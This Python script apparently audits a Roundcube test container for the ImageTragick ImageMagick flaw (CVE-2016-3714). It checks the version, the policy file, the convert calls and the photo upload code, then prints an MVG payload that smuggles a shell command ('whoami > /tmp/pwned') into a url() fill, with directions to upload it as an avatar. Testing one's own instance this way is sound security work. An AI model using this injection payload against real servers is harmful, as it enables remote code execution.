#!/usr/bin/env python3
"""
Проверка ImageMagick RCE (ImageTragick CVE-2016-3714)
"""
import subprocess

CONTAINER = "roundcube_test"

def docker_exec(cmd):
    result = subprocess.run(
        ["wsl", "docker", "exec", CONTAINER, "sh", "-c", cmd],
        capture_output=True, text=True
    )
    return result.stdout

print("="*70)
print("ПРОВЕРКА IMAGEMAGICK RCE (IMAGETRAGICK)")
print("="*70)

# 1. Проверяем версию ImageMagick
print("\n[1] Версия ImageMagick:")
version = docker_exec("convert -version 2>/dev/null || identify -version 2>/dev/null || echo 'Not installed'")
print(version[:500] if version else "[!] ImageMagick не установлен")

# 2. Проверяем политику безопасности
print("\n[2] Политика безопасности ImageMagick:")
policy = docker_exec("cat /etc/ImageMagick-6/policy.xml 2>/dev/null || cat /etc/ImageMagick-7/policy.xml 2>/dev/null || echo 'Policy not found'")
print(policy[:800] if len(policy) > 50 else policy)

# 3. Смотрим КАК вызывается convert
print("\n[3] Код вызова ImageMagick convert:")
convert_code = docker_exec("""
sed -n '160,175p' /var/www/html/program/lib/Roundcube/rcube_image.php
""")
print(convert_code)

# 4. Проверяем escapeshellarg на параметрах
print("\n[4] Проверка санитизации параметров для convert:")
escape_check = docker_exec("""
grep -B 10 'rcube::exec.*convert' /var/www/html/program/lib/Roundcube/rcube_image.php | head -20
""")
print(escape_check)

# 5. Проверяем где загружаются изображения
print("\n[5] Endpoints для upload изображений:")
img_upload = docker_exec("""
find /var/www/html/program/actions -name '*photo*' -o -name '*image*' -o -name '*avatar*'
""")
print(img_upload)

# 6. Читаем upload_photo.php
print("\n[6] Код upload_photo.php:")
photo_code = docker_exec("cat /var/www/html/program/actions/contacts/upload_photo.php | head -60")
print(photo_code)

print("\n" + "="*70)
print("ВЫВОДЫ:")
print("="*70)
print("""
IMAGEMAGICK RCE ВОЗМОЖЕН ЕСЛИ:
1. ImageMagick установлен (проверить версию)
2. Policy.xml разрешает опасные coders (MVG, MSL, etc)
3. Можем загрузить crafted изображение

PAYLOAD (ImageTragick):
push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com/image.jpg"|whoami > /tmp/pwned")'
pop graphic-context

Сохранить как .mvg или .svg и загрузить как photo/avatar
""")

